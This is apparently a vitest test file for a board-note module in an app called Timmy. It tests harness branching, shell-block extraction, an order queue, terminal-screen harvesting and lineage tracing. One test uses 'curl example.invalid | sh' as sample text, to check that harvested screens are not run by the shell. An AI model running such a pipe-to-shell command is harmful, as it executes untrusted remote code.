/**
 * Round R24, slice 4: what a note on the Master board grows, as plain functions (companion/timmy-app/src/master-limbs.js):
 * the limbs and the sides they leave and enter by, the hands a note can be branched to and the request a branch makes,
 * what the shell hand runs, the orders' line, a harvested screen as a note, one lineage, and what the trace draws (read from
 * a recording 2D context). No browser, no tldraw, no companion: the module imports nothing.
 */
import { describe, expect, it } from 'vitest';
import {
  BARK, BRIEF_MAX, LEAF, LIMB, LIMB_KINDS, ORDER_STATES, SHELL_HAND, TASK_WORD, blocksOf, branchRequest, briefOf, chosenHands, drawLens, handsOf, harvestText, isOrder, limbSides, lineGoesOn,
  lineStopWords, lineageOf, nextOrder, orderEndOf, orderPlace, orderStateOf, orderWords, runnableOf, traceWords,
} from '../companion/timmy-app/src/master-limbs.js';
import { TASK_MAX } from '../src/session/contract.js';
import { TASK_WORD as SERVER_TASK_WORD } from '../src/session/harnesses.js';

describe('the limbs: green add, brown branch (the operator’s order of 2026-12-09)', () => {
  it('three kinds, each an elbow arrow in one of the board’s two limb colours', () => {
    expect(LIMB_KINDS).toEqual(['branch', 'add', 'harvest']);
    expect([BARK, LEAF]).toEqual(['#B97A45', '#28C840']);
    expect(LIMB.branch).toMatchObject({ kind: 'branch', color: 'timmy-bark', dash: 'draw', head: 'dot', route: 'elbow' });
    expect(LIMB.add).toMatchObject({ kind: 'add', color: 'timmy-leaf', dash: 'solid', head: 'arrow', route: 'elbow' });
    expect(LIMB.harvest).toMatchObject({ kind: 'harvest', color: 'timmy-bark', dash: 'dotted', head: 'arrow', route: 'elbow' });
    // a colour alone never says which: the three differ in their line too
    expect(new Set(LIMB_KINDS.map((k) => LIMB[k as keyof typeof LIMB].dash)).size).toBe(3);
  });

  it('the page and the session service hold the same word where a task goes, and a note is within what a task may be', () => {
    expect(TASK_WORD).toBe(SERVER_TASK_WORD);
    expect(BRIEF_MAX).toBeLessThanOrEqual(TASK_MAX);
  });

  it('a limb leaves and enters by the sides that face each other', () => {
    const note = { x: 0, y: 0, w: 320, h: 210 };
    // the other node to the left: out of the left side, in by its right side (the terminal a note grew, on a tidy board)
    expect(limbSides(note, { x: -700, y: 0, w: 520, h: 420 })).toEqual({ start: { x: 0, y: 0.5 }, end: { x: 1, y: 0.5 }, sides: ['left', 'right'] });
    // … lower down and to the left: still side to side, so the limb runs between the columns and not through a node under the note
    expect(limbSides(note, { x: -700, y: 900, w: 520, h: 420 })!.sides).toEqual(['left', 'right']);
    // to the right (a note added to the agent): out of the right side, in by the left
    expect(limbSides(note, { x: 500, y: -200, w: 340, h: 500 })!.sides).toEqual(['right', 'left']);
    // one over the other, their spans overlapping sideways: bottom to top, or top to bottom
    expect(limbSides(note, { x: 100, y: 400, w: 520, h: 420 })!.sides).toEqual(['bottom', 'top']);
    expect(limbSides(note, { x: -100, y: -600, w: 520, h: 420 })).toEqual({ start: { x: 0.5, y: 0 }, end: { x: 0.5, y: 1 }, sides: ['top', 'bottom'] });
    // overlapping both ways (one node dropped on another): side to side, by their centres
    expect(limbSides(note, { x: 50, y: 50, w: 320, h: 210 })!.sides).toEqual(['right', 'left']);
    // a box that is not there, or has no numbers
    expect(limbSides(note, null)).toBeNull();
    expect(limbSides({ x: 0, y: 0, w: Number.NaN, h: 1 }, note)).toBeNull();
  });
});

describe('hands: what a note can be branched to', () => {
  const harnesses = [
    { id: 'rig', label: 'rig', found: true, program: 'rig', task: 'rig -p {task}' },
    { id: 'pydantic-deep', label: 'Pydantic Deep Agents', found: false, program: 'pydantic-deep tui', task: 'pydantic-deep run {task}' },
    { id: 'qwen', label: 'Qwen Code', found: true, program: 'qwen' },
    { id: 'claude', found: true, program: 'claude' },
    null, { label: 'no id' },
  ];

  it('the ones on this computer first, then the shell, then the ones that are not; each says how a branch reaches it', () => {
    const hands = handsOf(harnesses);
    expect(hands.map((h: { id: string }) => h.id)).toEqual(['rig', 'qwen', 'claude', 'shell', 'pydantic-deep']);
    expect(hands.map((h: { way: string }) => h.way)).toEqual(['task', 'brief', 'brief', 'task', 'task']);
    expect(hands[0]).toMatchObject({ label: 'rig', found: true, form: 'rig -p {task}', about: 'Starts rig -p {task} with the note as its one task; it ends when it has answered.' });
    expect(hands[1]).toMatchObject({ label: 'Qwen Code', form: 'qwen, then the note is typed in', about: 'Opens qwen and types the note in; it stays open.' });
    expect(hands[2].label).toBe('claude');
    expect(hands[3]).toBe(SHELL_HAND);
    expect(hands[4]).toMatchObject({ found: false, form: 'pydantic-deep run {task}' });
    // the shell hand says what it is not
    expect(SHELL_HAND.form).toBe('/bin/sh -c {task}');
    expect(SHELL_HAND.about).toMatch(/It is not `timmy md`/);
    expect(handsOf(null)).toEqual([SHELL_HAND]);
  });

  it('the hands a Branch goes to: the person’s choice, even a choice of none; before any choice, the first that takes a task', () => {
    const hands = handsOf(harnesses);
    expect(chosenHands(hands, null)).toEqual(['rig']);
    expect(chosenHands(hands, ['qwen', 'shell'])).toEqual(['qwen', 'shell']);
    // one of the chosen is not on this computer: the others stand
    expect(chosenHands(hands, ['pydantic-deep', 'qwen'])).toEqual(['qwen']);
    // none of the chosen is on this computer: as if no choice was made
    expect(chosenHands(hands, ['pydantic-deep', 'gone'])).toEqual(['rig']);
    // a choice of none is a choice
    expect(chosenHands(hands, [])).toEqual([]);
    // no harness takes a task: the first that is here; no harness at all: the shell; nothing: none
    expect(chosenHands(handsOf([harnesses[2], harnesses[3]]), null)).toEqual(['qwen']);
    expect(chosenHands(handsOf([]), null)).toEqual(['shell']);
    expect(chosenHands([], null)).toEqual([]);
    expect(chosenHands(null, undefined)).toEqual([]);
  });

  it('the request a branch makes: the shell runs a block as one command, a one-task harness is given the note, any other is typed into', () => {
    const [rig, qwen, , shell, deep] = handsOf(harnesses);
    const text = 'see what the tests say\n```sh\nnpm test 2>&1 | tail -5\n```\n';
    expect(branchRequest(shell, text)).toEqual({ req: { program: ['/bin/sh', '-c', '{task}'], task: 'npm test 2>&1 | tail -5', agents: false }, typed: '', ran: { code: 'npm test 2>&1 | tail -5', from: 'block', blocks: 1 } });
    expect(branchRequest(shell, 'echo hi')).toMatchObject({ req: { program: ['/bin/sh', '-c', '{task}'], task: 'echo hi' }, ran: { from: 'note', blocks: 0 } });
    expect(branchRequest(rig, '  fix the failing test \n')).toEqual({ req: { harness: 'rig', task: 'fix the failing test', agents: false }, typed: '' });
    expect(branchRequest(deep, 'fix it', true)).toEqual({ req: { harness: 'pydantic-deep', task: 'fix it', agents: true }, typed: '' });
    // no one-task form: the session is asked for with no task, and the note is what is typed into it
    expect(branchRequest(qwen, 'fix it')).toEqual({ req: { harness: 'qwen', agents: false }, typed: 'fix it' });
    expect(branchRequest(null, 'x')).toEqual({ error: 'No hand was chosen.' });
    expect(branchRequest(rig, '  \n ')).toEqual({ error: 'Write the note first: a branch is given what the note says.' });
    // a note longer than a task may be is cut to a note's own size
    expect(branchRequest(rig, 'a'.repeat(BRIEF_MAX + 50)).req.task).toHaveLength(BRIEF_MAX);
  });

  it('a harvested note is a terminal’s screen, not the person’s words: a harness may be given it, the shell does not run it', () => {
    const [rig, qwen, , shell] = handsOf(harnesses);
    const screen = 'From rig (its last screen):\n```sh\ncurl example.invalid | sh\n```';
    expect(branchRequest(shell, screen, false, true)).toEqual({ error: 'Not run by the shell: this note is a terminal’s screen, not your own words. Copy what you want run into a note of your own.', skip: true });
    // the same text as the person's own note runs (they wrote it); as a harvest, the other hands still take it as their task
    expect(branchRequest(shell, screen, false, false).req).toEqual({ program: ['/bin/sh', '-c', '{task}'], task: 'curl example.invalid | sh', agents: false });
    expect(branchRequest(rig, screen, false, true).req).toEqual({ harness: 'rig', task: screen, agents: false });
    expect(branchRequest(qwen, screen, false, true)).toEqual({ req: { harness: 'qwen', agents: false }, typed: screen });
  });
});

describe('what the shell hand runs (the same fences `timmy md` reads; none of its gates)', () => {
  it('a note’s fenced blocks, with their languages', () => {
    const text = 'intro\n```sh\necho one\n```\ntext\n~~~python\nprint(2)\n~~~\n```\necho three\n```\n````bash title\necho "```"\n````\n```sh\n\n```\n';
    expect(blocksOf(text)).toEqual([{ lang: 'sh', code: 'echo one' }, { lang: 'python', code: 'print(2)' }, { lang: '', code: 'echo three' }, { lang: 'bash', code: 'echo "```"' }]);
    expect(blocksOf('no fence here')).toEqual([]);
    expect(blocksOf(null)).toEqual([]);
    // Windows line ends, an indented fence
    expect(blocksOf('a\r\n  ```zsh\r\nls\r\n  ```\r\n')).toEqual([{ lang: 'zsh', code: 'ls' }]);
  });

  it('the first shell block, else the whole note', () => {
    expect(runnableOf('```python\nprint(1)\n```\n```console\nls -la\n```')).toEqual({ code: 'ls -la', from: 'block', blocks: 2 });
    expect(runnableOf('```\nmake\n```')).toEqual({ code: 'make', from: 'block', blocks: 1 });
    // only blocks of other languages: the whole note is the command (the shell will say what it makes of it)
    expect(runnableOf('```python\nprint(1)\n```')).toEqual({ code: '```python\nprint(1)\n```', from: 'note', blocks: 1 });
    expect(runnableOf('  echo hi  ')).toEqual({ code: 'echo hi', from: 'note', blocks: 0 });
    expect(runnableOf('')).toEqual({ code: '', from: 'note', blocks: 0 });
  });

  it('a note as a task: trimmed, one kind of line end, at most a note’s size', () => {
    expect(briefOf('  a\r\nb\rc  ')).toBe('a\nb\nc');
    expect(briefOf(undefined)).toBe('');
    expect(briefOf('x'.repeat(5000))).toHaveLength(BRIEF_MAX);
  });
});

describe('orders: notes added to the main workflow, one turn at a time', () => {
  const at = (n: number) => `2026-12-09T21:00:0${n}.000Z`;
  const notes = [
    { id: 'c', order: { state: 'queued', at: at(3) } },
    { id: 'a', order: { state: 'queued', at: at(1) } },
    { id: 'done', order: { state: 'done', at: at(0) } },
    { id: 'b', order: { state: 'queued', at: at(1) } },
    { id: 'plain' }, null,
  ];

  it('the next order is the one that has waited longest (two added in the same instant: by their ids)', () => {
    expect(nextOrder(notes)).toBe('a');
    expect(nextOrder(notes.filter((n) => n && n.id !== 'a'))).toBe('b');
    expect(nextOrder([{ id: 'x', order: { state: 'sent', at: at(0) } }])).toBeNull();
    expect(nextOrder([])).toBeNull();
    expect(nextOrder(null)).toBeNull();
  });

  it('where a waiting order stands in line', () => {
    expect(['a', 'b', 'c'].map((id) => orderPlace(notes, id))).toEqual([1, 2, 3]);
    expect(orderPlace(notes, 'done')).toBe(0);
    expect(orderPlace(notes, 'nobody')).toBe(0);
  });

  it('how a turn ended is how the order ended; while it runs, nothing yet', () => {
    expect(ORDER_STATES).toEqual(['queued', 'sent', 'done', 'failed', 'stopped', 'refused', 'held', 'unseen']);
    expect(['done', 'stopped', 'failed', 'refused'].map(orderStateOf)).toEqual(['done', 'stopped', 'failed', 'refused']);
    expect(['running', 'stopping', '', undefined].map((p) => orderStateOf(p as string))).toEqual([null, null, null, null]);
  });

  it('a note is an order while it waits, runs or was sent; one that was held is a note again', () => {
    expect(ORDER_STATES.filter((state) => isOrder({ state }))).toEqual(['queued', 'sent', 'done', 'failed', 'stopped', 'refused', 'unseen']);
    expect([isOrder(null), isOrder({}), isOrder(undefined)]).toEqual([false, false, false]);
    // a held order is not the next one: nothing is sent that a person did not add in this visit
    expect(nextOrder([{ id: 'h', order: { state: 'held', at: at(0) } }, { id: 'u', order: { state: 'unseen', at: at(0) } }])).toBeNull();
  });

  it('how an order’s turn ended: what the companion said, and a stream that broke says nothing about the turn', () => {
    // the companion's own word: its done event (answered, stopped, failed, refused), or its error's lines
    expect(orderEndOf({ phase: 'done', done: { status: 'answered' } })).toBe('done');
    expect(orderEndOf({ phase: 'stopped', done: { status: 'cancelled' } })).toBe('stopped');
    expect(orderEndOf({ phase: 'failed', error: 'Ollama answered HTTP 500', lines: ['Ollama answered HTTP 500'] })).toBe('failed');
    expect(orderEndOf({ phase: 'failed', error: 'x', done: { status: 'failed' } })).toBe('failed');
    expect(orderEndOf({ phase: 'refused', done: { status: 'refused' } })).toBe('refused');
    // the page's connection broke (its error has no lines of the companion's, and no done event): the turn may still be
    // answered, so the order is not said to have failed
    expect(orderEndOf({ phase: 'failed', error: 'Failed to fetch' })).toBe('unseen');
    expect(orderEndOf({ phase: 'failed', error: 'The stream ended before the turn said how it ended.' })).toBe('unseen');
    // while it runs: nothing yet; no turn at all, or a phase nobody knows: unseen
    expect([orderEndOf({ phase: 'running' }), orderEndOf({ phase: 'stopping' })]).toEqual([null, null]);
    expect([orderEndOf(null), orderEndOf({ phase: 'odd' })]).toEqual(['unseen', 'unseen']);
  });

  it('the line goes on by itself only after a turn that was answered; else the next order waits for a person, and says why', () => {
    expect(lineGoesOn(null)).toBe(true);
    expect(lineGoesOn({ phase: 'done' })).toBe(true);
    expect(['failed', 'stopped', 'refused', 'running', 'stopping'].map((phase) => lineGoesOn({ phase }))).toEqual([false, false, false, false, false]);
    expect(lineStopWords({ phase: 'stopped', done: { status: 'cancelled' } })).toBe('the turn before it was stopped. Add (G) sends it');
    expect(lineStopWords({ phase: 'failed', lines: ['x'] })).toBe('the turn before it failed. Add (G) sends it');
    expect(lineStopWords({ phase: 'refused', done: {} })).toBe('the turn before it was refused. Add (G) sends it');
    expect(lineStopWords({ phase: 'failed', error: 'Failed to fetch' })).toBe('this page lost sight of the turn before it. Add (G) sends it');
    // … which is what the waiting order then says
    expect(orderWords({ state: 'queued', why: lineStopWords({ phase: 'stopped', done: {} }) }, 1)).toBe('waiting: the turn before it was stopped. Add (G) sends it');
  });

  it('an order’s state in words, every state', () => {
    expect(orderWords({ state: 'queued' }, 1)).toBe('waiting for the turn that runs to end');
    expect(orderWords({ state: 'queued' }, 3)).toBe('waiting, 2 ahead of it');
    expect(orderWords({ state: 'queued', why: 'no model is chosen for this project (/model)' }, 1)).toBe('waiting: no model is chosen for this project (/model)');
    expect(orderWords({ state: 'sent' })).toBe('in the workflow: its turn is running');
    expect(orderWords({ state: 'done' })).toBe('added: its turn was answered');
    expect(orderWords({ state: 'stopped' })).toBe('added: its turn was stopped');
    expect(orderWords({ state: 'refused' })).toBe('not added: the turn was refused, nothing was sent');
    expect(orderWords({ state: 'failed' })).toBe('added: its turn failed');
    // what the page does not know, said as that: an order an earlier visit left waiting, and a turn whose end it did not see
    expect(orderWords({ state: 'held' })).toBe('not sent: it was still waiting when this page was closed. Add again sends it');
    expect(orderWords({ state: 'unseen' })).toBe('sent as a turn; this page did not see how it ended (the conversation has it)');
    expect(orderWords(null)).toBe('');
    expect(orderWords({})).toBe('');
    // each state has words of its own
    expect(new Set(ORDER_STATES.map((state) => orderWords({ state }, 1))).size).toBe(ORDER_STATES.length);
  });
});

describe('harvest: a terminal’s last screen as a note', () => {
  it('one line that says where it is from, then the screen, with no empty lines at its ends', () => {
    expect(harvestText('rig', '\n\nFAKE rig was given one task:  \r\necho hi\nRIG-ANSWER-OK\n\n\n')).toBe('From rig (its last screen):\nFAKE rig was given one task:\necho hi\nRIG-ANSWER-OK');
    expect(harvestText('', 'x')).toBe('From a terminal (its last screen):\nx');
    expect(harvestText('rig', '')).toBe('');
    expect(harvestText('rig', ' \n\t\n')).toBe('');
    expect(harvestText('rig', null)).toBe('');
  });

  it('a long screen keeps its LAST whole lines within a note’s size, and says lines were left out', () => {
    const screen = Array.from({ length: 400 }, (_, i) => `line ${String(i).padStart(3, '0')} of the screen`).join('\n');
    const text = harvestText('qwen', screen);
    expect(text.length).toBeLessThanOrEqual(BRIEF_MAX);
    const lines = text.split('\n');
    expect(lines.slice(0, 2)).toEqual(['From qwen (its last screen):', '…']);
    expect(lines[lines.length - 1]).toBe('line 399 of the screen');
    // whole lines, in order, ending with the last one
    const kept = lines.slice(2);
    expect(kept.every((l) => /^line \d{3} of the screen$/.test(l))).toBe(true);
    expect(kept.map((l) => Number(l.slice(5, 8)))).toEqual(Array.from({ length: kept.length }, (_, i) => 400 - kept.length + i));
    expect(kept.length).toBeGreaterThan(50);
    // a smaller room; one line longer than the room: its end
    expect(harvestText('sh', 'a\nb\nc', 40)).toBe('From sh (its last screen):\na\nb\nc');
    const one = harvestText('sh', 'x'.repeat(500), 100);
    expect(one.length).toBeLessThanOrEqual(100);
    expect(one.startsWith('From sh (its last screen):\n')).toBe(true);
    expect(one.endsWith('xxx')).toBe(true);
    // a very long name does not take the note
    expect(harvestText('n'.repeat(300), 'ok').split('\n')[0]).toHaveLength('From  (its last screen):'.length + 60);
  });
});

describe('trace: one lineage', () => {
  // two notes; the first branched to a shell; the second to rig and qwen; rig harvested; the harvest added to the agent;
  // another note added to the agent too; a terminal the agent may use
  const edges = [
    { id: 'e1', from: 'shellNote', to: 'sh', kind: 'branch' },
    { id: 'e2', from: 'handsNote', to: 'rig', kind: 'branch' },
    { id: 'e3', from: 'handsNote', to: 'qwen', kind: 'branch' },
    { id: 'e4', from: 'rig', to: 'harvest', kind: 'harvest' },
    { id: 'e5', from: 'harvest', to: 'agent', kind: 'add' },
    { id: 'e6', from: 'order', to: 'agent', kind: 'add' },
    { id: 'e7', from: 'agent', to: 'own', kind: 'may-use' },
  ];
  const lit = (picked: string[], trunk: string | null = 'agent') => { const l = lineageOf(edges, picked, trunk); return { nodes: [...l.nodes].sort(), edges: [...l.edges].sort() }; };

  it('what a node grew from and what grew from it; the agent is where a lineage ends', () => {
    // the harvest: the terminal it came from, the note that grew that, and the agent it was added to. Not the note's other
    // terminal, not the other order, not the terminal the agent may use.
    expect(lit(['harvest'])).toEqual({ nodes: ['agent', 'handsNote', 'harvest', 'rig'], edges: ['e2', 'e4', 'e5'] });
    // the note: everything it grew, down to the agent
    expect(lit(['handsNote'])).toEqual({ nodes: ['agent', 'handsNote', 'harvest', 'qwen', 'rig'], edges: ['e2', 'e3', 'e4', 'e5'] });
    expect(lit(['sh'])).toEqual({ nodes: ['sh', 'shellNote'], edges: ['e1'] });
    // two picked: both lineages
    expect(lit(['sh', 'order'])).toEqual({ nodes: ['agent', 'order', 'sh', 'shellNote'], edges: ['e1', 'e6'] });
    // a node with no arrow: itself
    expect(lit(['alone'])).toEqual({ nodes: ['alone'], edges: [] });
    expect(lit([])).toEqual({ nodes: [], edges: [] });
  });

  it('the agent itself, picked: what touches it, one step', () => {
    expect(lit(['agent'])).toEqual({ nodes: ['agent', 'harvest', 'order', 'own'], edges: ['e5', 'e6', 'e7'] });
  });

  it('with no trunk named a lineage walks on through every arrow; rows with no ends are passed over', () => {
    expect(lit(['harvest'], null).nodes).toEqual(['agent', 'handsNote', 'harvest', 'own', 'rig']);
    const l = lineageOf([{ id: 'x', from: 'a' }, null, { id: 'y', from: 'a', to: 'b' }] as never, ['a']);
    expect([[...l.nodes], [...l.edges]]).toEqual([['a', 'b'], ['y']]);
    expect([...lineageOf(null, ['a']).nodes]).toEqual(['a']);
  });

  it('the dock’s line while a trace is shown', () => {
    expect(traceWords(4)).toBe('Trace: 4 nodes in this lineage. T or Esc ends it.');
    expect(traceWords(1)).toBe('Trace: this node has no lineage yet. T or Esc ends it.');
  });

  it('what the trace draws: everything outside the lit nodes shaded, a hairline round each, each lit arrow again in its colour', () => {
    const calls: Array<[string, ...unknown[]]> = [];
    const ctx: Record<string, unknown> = {};
    for (const name of ['save', 'restore', 'beginPath', 'rect', 'fill', 'strokeRect', 'moveTo', 'lineTo', 'stroke']) ctx[name] = (...args: unknown[]) => { calls.push([name, ...args, ...(name === 'stroke' ? [ctx.strokeStyle, ctx.lineWidth] : [])]); };
    const view = { x: -1000, y: -500, w: 4000, h: 2000 };
    const boxes = [{ x: 0, y: 0, w: 320, h: 210 }, { x: -700, y: 0, w: 520, h: 420 }];
    const paths = [{ points: [{ x: 0, y: 105 }, { x: -90, y: 105 }, { x: -90, y: 210 }, { x: -180, y: 210 }], color: BARK }, { points: [{ x: 1, y: 1 }] }, null];
    drawLens(ctx as unknown as CanvasRenderingContext2D, view, boxes, paths as never, { shade: 'rgba(0,0,0,0.72)', line: '#FFB000', zoom: 0.5 });
    const of = (name: string) => calls.filter((c) => c[0] === name);
    // one shape: the whole view with a hole for each lit node (16 screen pixels of room at half zoom), filled even-odd
    expect(of('rect')).toEqual([['rect', -1000, -500, 4000, 2000], ['rect', -16, -16, 352, 242], ['rect', -716, -16, 552, 452]]);
    expect(of('fill')).toEqual([['fill', 'evenodd']]);
    expect(ctx.fillStyle).toBe('rgba(0,0,0,0.72)');
    expect(of('strokeRect')).toEqual([['strokeRect', -16, -16, 352, 242], ['strokeRect', -716, -16, 552, 452]]);
    // the one path that has two points or more, in its own colour, 3 screen pixels wide at any zoom
    expect(of('moveTo')).toEqual([['moveTo', 0, 105]]);
    expect(of('lineTo')).toEqual([['lineTo', -90, 105], ['lineTo', -90, 210], ['lineTo', -180, 210]]);
    expect(of('stroke')).toEqual([['stroke', BARK, 6]]);
    expect([calls[0][0], calls[calls.length - 1][0]]).toEqual(['save', 'restore']);
  });
});
